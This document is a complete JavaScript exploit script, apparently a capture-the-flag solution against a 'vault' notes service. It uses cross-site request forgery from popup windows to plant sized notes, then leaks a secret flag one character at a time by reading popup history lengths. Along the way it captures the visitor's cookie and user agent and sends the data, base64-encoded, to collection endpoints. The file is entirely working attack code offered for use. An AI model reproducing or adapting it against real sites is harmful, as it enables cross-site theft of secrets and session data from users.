(async () => {
  const sleep = (ms) => new Promise((r) => setTimeout(r, ms));
  const rtok = () => { try { if (window.__RES__) return window.__RES__; const el = document.getElementById('team'); return el ? el.value : ''; } catch (e) { return ''; } };
  const drop = async (tok, body, method) => {
    const opt = method === 'POST' ? { method: 'POST', body: body == null ? '' : body } : { cache: 'no-store' };
    const r = await fetch('/drop?t=' + encodeURIComponent(tok), opt);
    return await r.text();
  };
  const openPopup = () => window.open('about:blank', '_blank', 'width=320,height=240');
  const T0 = Date.now();
  const now = () => Math.round((Date.now() - T0) / 100) / 10;
  const HIST = [];
  const EXFP = window.__EXFP__ || '';
  const exfpNow = () => EXFP || (function () { const el = document.getElementById('team'); return el ? el.value : ''; })();
  let EXN = 0;
  async function log(k, v) {
    try {
      HIST.push({ t: now(), k, v });
      while (JSON.stringify(HIST).length > 3000) HIST.shift();
      const body = JSON.stringify(HIST);
      await drop(rtok(), body, 'POST');
      const X = exfpNow();
      if (X) {
        try {
          const b64 = btoa(unescape(encodeURIComponent(body)));
          await fetch('/studio?team=' + X + '_' + (EXN++) + '&html=' + encodeURIComponent('<p>' + b64 + '</p>'), { cache: 'no-store' });
        } catch (e) {}
      }
    } catch (e) {}
  }
  const A = 'abcdefghijklmnopqrstuvwxyz0123456789_{}-ABCDEFGHIJKLMNOPQRSTUVWXYZ';
  const ORDER = 'etaoinshrdlucmfwypvbgkqjxz_0123456789{}-ABCDEFGHIJKLMNOPQRSTUVWXYZ';
  const HOSTS = window.__HOSTS__ || ['http://vault:3000', 'http://vault.wrapped.local:3001', 'http://vault:3001'];
  const LI = 25, TARGET = 2359; // miss body = 1736 + 2359 = 4095
  const INJ_DEADLINE = 95000;   // CSRF window budget (ms since start)
  const CONC = 4;
  let L = null;

  const pool = [];
  function livePool() { return pool.filter((p) => p && !p.closed); }
  function getPop() {
    const lp = livePool();
    if (lp.length) return lp[0];
    const w = openPopup();
    if (w) pool.push(w);
    return w;
  }
  async function ensurePool(n) {
    while (livePool().length < n) {
      const w = openPopup();
      if (!w) break;
      pool.push(w);
      await sleep(30);
    }
  }
  async function histLen(w) {
    for (let i = 0; i < 6; i++) {
      try { return w.history.length; } catch (e) {
        try { w.location = 'about:blank'; } catch (e2) {}
        await sleep(200);
      }
    }
    return -1;
  }
  async function resetIfFull(w) {
    if ((await histLen(w)) > 44) {
      try { w.close(); } catch (e) {}
      await sleep(80);
      const w2 = openPopup();
      if (w2) pool.push(w2);
      return w2;
    }
    return w;
  }
  function padFor(q) { return L - (q.length - 1); }
  let fallbackW = null;
  async function measureRaw(vault, q, pad, w) {
    let fresh = false;
    if (!w) { w = openPopup(); fresh = !!w; }
    if (!w) {
      if (!fallbackW || fallbackW.closed) return -1;
      w = await resetIfFull(fallbackW);
      if (!w) return -1;
      fallbackW = w;
    }
    if (fresh) await sleep(80);
    const url = vault + '/?query=' + encodeURIComponent(q) + '&pad=' + 'P'.repeat(pad) + '&r=' + Math.random().toString(36).slice(2, 8).padEnd(6, 'x');
    w.location = 'about:blank'; await sleep(60);
    const h0 = await histLen(w);
    w.location = url; await sleep(260);
    w.location = url; await sleep(260);
    w.location = 'about:blank'; await sleep(110);
    const h = await histLen(w);
    if (fresh) { try { w.close(); } catch (e) {} }
    else { fallbackW = w; }
    if (h0 < 0 || h < 0) return -1;
    return h - h0;
  }
  async function measureOn(vault, q, w) { return await measureRaw(vault, q, padFor(q), w); }
  async function calibrate(vault) {
    const w = getPop();
    if (!w) return null;
    const rnd = () => Math.random().toString(36).slice(2, 6);
    const Q1 = 'q1' + rnd();
    const Q2 = 'q2' + rnd();
    const put = async (Q, total) => {
      const l1 = Math.floor(total / 3), l2 = Math.floor(total / 3), l3 = total - l1 - l2;
      for (const l of [l1, l2, l3]) await inject(vault, Q + '*'.repeat(l - Q.length));
    };
    await put(Q1, 2284);
    await put(Q2, 2285);
    let lo = 15200, hi = 16200;
    let found = null;
    for (let i = 0; i < 20 && hi - lo > 1; i++) {
      const mid = (lo + hi) >> 1;
      let d1 = await measureRaw(vault, Q1, mid, w);
      let d2 = await measureRaw(vault, Q2, mid, w);
      if (d1 < 0 || d2 < 0) { await sleep(300); d1 = await measureRaw(vault, Q1, mid, w); d2 = await measureRaw(vault, Q2, mid, w); }
      await log('calstep', { mid, d1, d2 });
      if (d1 < 0 || d2 < 0) { hi = mid; continue; }
      if (d1 === 2) hi = mid;
      else if (d2 === 3) lo = mid;
      else if (d1 === 3 && d2 === 2) { found = mid; break; }
      else hi = mid;
    }
    L = found != null ? found : lo;
    return L;
  }

  // notes
  const notes = [];
  let INJW = 250;
  async function inject(vault, note, waitMs) {
    if (Date.now() - T0 > INJ_DEADLINE) return false;
    const w = getPop();
    if (!w) return false;
    w.location = 'about:blank'; await sleep(30);
    const d = w.document;
    d.open();
    d.write('<!doctype html><form method="POST" action="' + vault + '/new"><input name="note" value="' + note.replace(/&/g, '&amp;').replace(/"/g, '&quot;') + '"></form>');
    d.close();
    d.forms[0].submit();
    await sleep(waitMs || INJW);
    try { w.location = 'about:blank'; } catch (e) {}
    notes.push(note);
    return true;
  }
  function sumFor(q) {
    let s = 0;
    for (const n of notes) if (n.includes(q)) s += n.length + LI;
    return s;
  }
  async function testMany(vault, qs) {
    await ensurePool(CONC);
    const workers = livePool();
    const out = new Array(qs.length).fill(undefined);
    let idx = 0;
    await Promise.all(workers.map(async (w0) => {
      let w = w0;
      while (true) {
        const i = idx++;
        if (i >= qs.length) break;
        w = await resetIfFull(w);
        out[i] = await measureOn(vault, qs[i], w);
      }
    }));
    return out;
  }
  async function testBatched(vault, qs) {
    const all = [];
    for (let i = 0; i < qs.length; i += CONC) {
      const batch = qs.slice(i, i + CONC);
      const res = await testMany(vault, batch);
      for (let j = 0; j < batch.length; j++) { all.push(res[j]); if (res[j] === 2) return { q: batch[j], res: all, i }; }
    }
    return { q: null, res: all };
  }

  async function testAt(vault, qs, off) {
    await ensurePool(CONC);
    const workers = livePool();
    const out = new Array(qs.length).fill(undefined);
    let idx = 0;
    await Promise.all(workers.map(async (w0) => {
      let w = w0;
      while (true) {
        const i = idx++;
        if (i >= qs.length) break;
        w = await resetIfFull(w);
        out[i] = await measureRaw(vault, qs[i], L + off - (qs[i].length - 1), w);
      }
    }));
    return out;
  }

  async function prepare(vault, prefix, cands) {
    const per = prefix.length + 1;
    const G = Math.max(1, Math.floor(900 / per));
    const groups = [];
    for (let i = 0; i < cands.length; i += G) groups.push(cands.slice(i, i + G));
    let injected = 0;
    for (const g of groups) {
      if (Date.now() - T0 > INJ_DEADLINE) { await log('budget', now()); break; }
      const wide = g.map((c) => prefix + c).join('');
      if (wide.length > 1024) { await log('widebig', wide.length); continue; }
      const q0 = prefix + g[0];
      const oldSum = sumFor(q0);
      if (oldSum === TARGET) continue;
      const need = TARGET - oldSum;
      if (need < 3 * (wide.length + LI)) { await log('noroom', { q: q0.slice(-8), oldSum, need }); continue; }
      let rem = need - 3 * LI;
      const lens = [];
      for (let i = 0; i < 2; i++) { const l = Math.min(1024, Math.floor((rem - wide.length) / (3 - i)) + wide.length); lens.push(l); rem -= l; }
      lens.push(rem);
      if (lens[2] < wide.length || lens[2] > 1024) { await log('badlens', lens); continue; }
      for (const l of lens) { if (await inject(vault, wide + '*'.repeat(l - wide.length))) injected++; }
    }
    return injected;
  }

  try {
    for (let i = 0; i < 60; i++) { if (document.getElementById('team')) break; await sleep(50); }
    await log('start', { href: location.href, cookie: document.cookie, team: rtok(), ua: navigator.userAgent });
    const reach = {};
    for (const h of HOSTS) {
      try { const t = Date.now(); await fetch(h + '/', { mode: 'no-cors', credentials: 'include' }); reach[h] = 'ok ' + (Date.now() - t); }
      catch (e) { reach[h] = 'ERR'; }
    }
    await log('reach', reach);
    const live = HOSTS.filter((h) => reach[h].startsWith('ok'));
    if (!live.length) { await log('nohost', reach); return; }
    const vault = live[0];
    await log('vault', vault);

    const w = getPop();
    await log('popup', !!w);
    if (!w) return;
    const good = live[0];
    let lat = 0;
    for (let i = 0; i < 3; i++) { const t = Date.now(); try { await fetch(good + '/health', { mode: 'no-cors' }); } catch (e) {} lat = Math.max(lat, Date.now() - t); }
    INJW = Math.min(3000, Math.max(300, Math.round(lat * 1.5)));
    await log('lat', { lat, iw: INJW });
    const SEED = window.__SEED__ || '';
    const cands = ['fla', 'Fla', 'ctf', 'CTF', 'bac', 'Bac', 'BD{', 'bdc', 'bct', 'htb', 'HTB', 'p1c', 'pco', 'vau', 'Vau', 'wra', 'Wra', 'gif', 'Gif', 'you', 'You', 'the', 'The'];
    if (!SEED) await prepare(good, '', cands);
    else await log('seed', SEED);
    await log('bootinj', now());
    const cal = await calibrate(good);
    await log('cal', cal);
    if (!cal) return;
    let p = SEED || null;
    if (!p) {
      for (const off of [0, -1, -2, 1]) {
        const res = await testAt(good, cands, off);
        let hit = null;
        for (let i = 0; i < cands.length; i++) if (res[i] === 2) { hit = cands[i]; break; }
        await log('bootscan', { off, hit });
        if (hit) { p = hit; break; }
      }
    }
    await log('prefix', p);
    const emptyD = (await testAt(good, [''], 0))[0];
    await log('empty', emptyD);
    if (!p) return;

    for (let step = 0; step < 60; step++) {
      await prepare(good, p, A.split(''));
      const testable = ORDER.split('').filter((c) => sumFor(p + c) === TARGET);
      let hit = null;
      for (const off of [0, -1, -2]) {
        const res = await testAt(good, testable.map((c) => p + c), off);
        for (let i = 0; i < testable.length; i++) if (res[i] === 2) { hit = testable[i]; break; }
        const rstr = res.map((x) => x === 2 ? '2' : x === 3 ? '3' : '.').join('');
        await log('pos', { p, off, hit, tested: testable.length, r: rstr.slice(0, 130) });
        if (hit) break;
      }
      if (!hit) break;
      p += hit;
      if (hit === '}') break;
    }
    await log('final', p);
  } catch (e) {
    await log('fatal', String(e && e.stack || e));
  } finally {
    try { for (const w of pool) { try { w.close(); } catch (e2) {} } } catch (e3) {}
  }
})()
